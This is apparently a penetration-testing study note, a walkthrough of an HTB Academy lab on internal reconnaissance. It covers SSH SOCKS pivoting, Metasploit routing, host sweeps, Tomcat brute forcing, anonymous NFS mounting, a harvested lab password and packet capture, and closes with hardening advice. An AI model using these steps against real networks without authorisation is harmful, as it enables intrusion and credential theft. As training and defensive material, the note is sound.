---
tags:
  - cpts
  - penetration-testing
  - internal-information-gathering
date: "2023-10-19"
status: complete
difficulty: intermediate
---
---
tags:
  - cpts
  - pivoting
  - internal-recon
  - nfs
  - proxychains
  - lateral-movement
date: "2026-08-14"
status: complete
difficulty: advanced
---

# 🕵️ Internal Information Gathering

> [!ABSTRACT] Overview
> **Internal Information Gathering** transforms an **external foothold** into **comprehensive internal reconnaissance**. This phase focuses on establishing **SSH/Metasploit pivoting**, discovering **live hosts**, enumerating **Active Directory infrastructure**, and exploiting **misconfigured services** for credential harvesting and lateral movement preparation.

---

## 🔄 Pivoting Setup Methods

> [!INFO] SSH Dynamic Port Forwarding (SOCKS Proxy)
> The most stable and common method for pivoting into an internal network via a compromised Linux host.
> ```bash
> # Establish SSH SOCKS proxy
> ssh -D 8081 -i dmz01_key root@TARGET_IP
> 
> # Verify tunnel establishment
> netstat -antp | grep 8081
> # Output: tcp 0 0 127.0.0.1:8081 0.0.0.0:* LISTEN 122808/ssh
> ```
> 
> **ProxyChains Configuration:**
> ```bash
> # Add SOCKS proxy to proxychains config
> echo "socks4 127.0.0.1 8081" | sudo tee -a /etc/proxychains.conf
> 
> # Test connectivity through the pivot
> proxychains nmap -sT -p 21,22,80,8080 172.16.8.120
> ```

> [!EXAMPLE] Metasploit Autoroute Alternative
> Useful when SSH is not available or when operating entirely within the Metasploit framework.
> ```bash
> # 1. Generate Meterpreter payload & catch with multi/handler (standard workflow)
> 
> # 2. Setup autoroute on the active session
> use post/multi/manage/autoroute
> set SESSION 1
> set SUBNET 172.16.8.0
> run
> 
> # 3. Start SOCKS proxy for Metasploit to use with Proxychains
> use auxiliary/server/socks_proxy
> set SRVPORT 1080
> run
> ```

---

## 🔍 Internal Host Discovery

> [!EXAMPLE] Network Scanning Approaches
> **Method 1: Bash ping sweep (Fast, executed from pivot host)**
> ```bash
> for i in $(seq 254); do ping 172.16.8.$i -c1 -W1 & done | grep from
> ```
> 
> **Method 2: Metasploit ping sweep**
> ```bash
> use post/multi/gather/ping_sweep
> set RHOSTS 172.16.8.0/23
> set SESSION 1
> run
> ```
> 
> **Method 3: ProxyChains Nmap (Slow but comprehensive)**
> ```bash
> proxychains nmap -sn 172.16.8.0/23
> ```

> [!CHECK] Discovered Infrastructure & Prioritization
> **Network topology mapping:**
> - `172.16.8.3` - Domain Controller (DNS, Kerberos, LDAP, SMB)
> - `172.16.8.20` - Windows Server (HTTP, NFS, RDP)
> - `172.16.8.50` - Windows Server (SMB, RDP, Tomcat 8080)
> - `172.16.8.120` - DMZ Host (current position)
> 
> **Service prioritization:**
> - **High:** NFS (172.16.8.20) - potential credential exposure.
> - **Medium:** Tomcat (172.16.8.50) - brute force target.
> - **Low:** Domain Controller (172.16.8.3) - hardened target, save for later.

---

## 📊 Service Enumeration Results

> [!INFO] 172.16.8.3 - Domain Controller Analysis
> ```bash
> # Key Ports: 53 (DNS), 88 (Kerberos), 389 (LDAP), 445 (SMB), 636 (LDAPS)
> 
> # SMB NULL session attempt:
> proxychains enum4linux -U -P 172.16.8.3
> # Result: NT_STATUS_ACCESS_DENIED (hardened configuration)
> # Domain identified: INLANEFREIGHT
> # Domain SID: S-1-5-21-2814148634-3729814499-1637837074
> ```

> [!INFO] 172.16.8.50 - Tomcat Server Analysis
> ```bash
> # Key Ports: 445 (SMB), 3389 (RDP), 8080 (Tomcat)
> 
> # Tomcat Manager brute force attempt:
> use auxiliary/scanner/http/tomcat_mgr_login
> set RHOSTS 172.16.8.50
> set STOP_ON_SUCCESS true
> run
> # Result: No successful authentication (hardened)
> ```

> [!ATTENTION] 172.16.8.20 - Windows Server + NFS (High Value)
> ```bash
> # Key Ports: 80 (HTTP/DNN), 445 (SMB), 2049 (NFS), 3389 (RDP)
> 
> # NFS share discovery:
> proxychains showmount -e 172.16.8.20
> # Result: /DEV01 (everyone) - anonymous access enabled!
> ```

---

## 📁 NFS Share Exploitation

> [!EXAMPLE] NFS Misconfiguration Assessment & Mounting
> ```bash
> # Mount NFS share (from pivot host or via proxychains/rpctools)
> mkdir /tmp/DEV01
> sudo mount -t nfs 172.16.8.20:/DEV01 /tmp/DEV01
> 
> # Share content analysis
> ls -la /tmp/DEV01/
> # Discovered: BuildPackages.bat, DNN/ (DotNetNuke directory), etc.
> ```

> [!SUCCESS] Credential Discovery in Config Files
> ```bash
> # DNN configuration analysis
> cd /tmp/DEV01/DNN/
> cat web.config
> 
> # Discovered credentials in XML:
> # <username>Administrator</username>
> # <password>
> #     <value>D0tn31Nuk3R0ck$$@123</value>
> # </password>
> ```

---

## 🌐 DotNetNuke (DNN) Analysis

> [!INFO] Application Assessment & Proxy Configuration
> **Credential validation:** `Administrator:D0tn31Nuk3R0ck$$@123` (Source: NFS share `web.config`).
> 
> **Firefox SOCKS Proxy Configuration (for GUI access):**
> 1. Settings → General → Network Settings.
> 2. Manual proxy configuration.
> 3. SOCKS Host: `127.0.0.1`, Port: `8081`.
> 4. SOCKS v5 selected.
> 5. **Crucial:** Check "Proxy DNS when using SOCKS v5".
> 
> *Now you can browse directly to `http://172.16.8.20/Login` in Firefox to access the DNN admin portal.*

---

## 📡 Network Traffic Analysis

> [!EXAMPLE] Packet Capture & Intelligence Gathering
> ```bash
> # Traffic monitoring from pivot host
> tcpdump -i ens192 -s 65535 -w ilfreight_pcap.pcap
> 
> # Analysis workflow:
> # 1. Transfer PCAP to attack host (via SCP/Python HTTP server)
> # 2. Open in Wireshark
> # 3. Filter for cleartext protocols (http, ftp, telnet) or NTLMSSP auth
> # 4. Identify additional internal hosts and communication patterns
> ```
> 
> **Network Intelligence Commands (on pivot host):**
> ```bash
> ip route           # Routing table analysis
> cat /etc/resolv.conf # DNS configuration (reveals DC IP)
> arp -a             # ARP table enumeration
> netstat -antup     # Active connections
> ```

---

## 🎯 Attack Surface Assessment

> [!CHECK] Target Prioritization Matrix
> **🔴 High-Priority Targets:**
> - **172.16.8.20 (DEV01):** DNN installation (admin access via NFS creds), Development environment (likely less hardened).
> 
> **🟡 Medium-Priority Targets:**
> - **172.16.8.50 (Windows Server):** Tomcat 10 installation, RDP/SMB services.
> 
> **🟢 Low-Priority / Hardened Targets:**
> - **172.16.8.3 (Domain Controller):** Active Directory services, hardened SMB (NULL session denied). Save for post-exploitation/AD attacks.

---

## 🎯 HTB Academy Lab

> [!SUCCESS] Lab Solution Summary
> **Internal reconnaissance chain:**
> 1. **SSH pivot setup:** Dynamic port forwarding (`-D 8081`).
> 2. **ProxyChains configuration:** SOCKS proxy integration.
> 3. **Host discovery:** Bash ping sweep identification.
> 4. **Service enumeration:** Nmap through pivot.
> 5. **NFS exploitation:** Anonymous share mounting (`/DEV01`).
> 6. **Credential discovery:** `web.config` analysis (`Administrator:D0tn31Nuk3R0ck$$@123`).
> 7. **Flag retrieval:** Located in `/DEV01/flag.txt`.

> [!CHECK] Learning Objectives
> **Technical skills:**
> - SSH dynamic port forwarding setup & ProxyChains configuration.
> - NFS share mounting and enumeration.
> - Configuration file analysis techniques.
> 
> **Professional methodology:**
> - Systematic internal reconnaissance & service prioritization.
> - Network topology mapping & evidence collection standards.

---

## 🛡️ Defensive Recommendations

> [!CAUTION] Network Security & Hardening
> **Network Segmentation:**
> - Implement proper DMZ isolation; DMZ hosts should *not* have unrestricted routing to internal subnets.
> - Monitor and restrict east-west traffic.
> 
> **Service Hardening:**
> - **Disable unnecessary NFS exports.** Never configure NFS shares with `(everyone)` or `no_root_squash`.
> - Implement strict NFS access controls (IP whitelisting, Kerberos authentication).
> - Secure configuration file storage; never leave production credentials in source code repositories or exposed shares.
> 
> **Monitoring and Detection:**
> - Deploy network traffic analysis to detect anomalous internal scanning (e.g., ICMP sweeps, Nmap SYN scans).
> - Alert on unusual SMB/NFS access patterns from DMZ or non-fileserver hosts.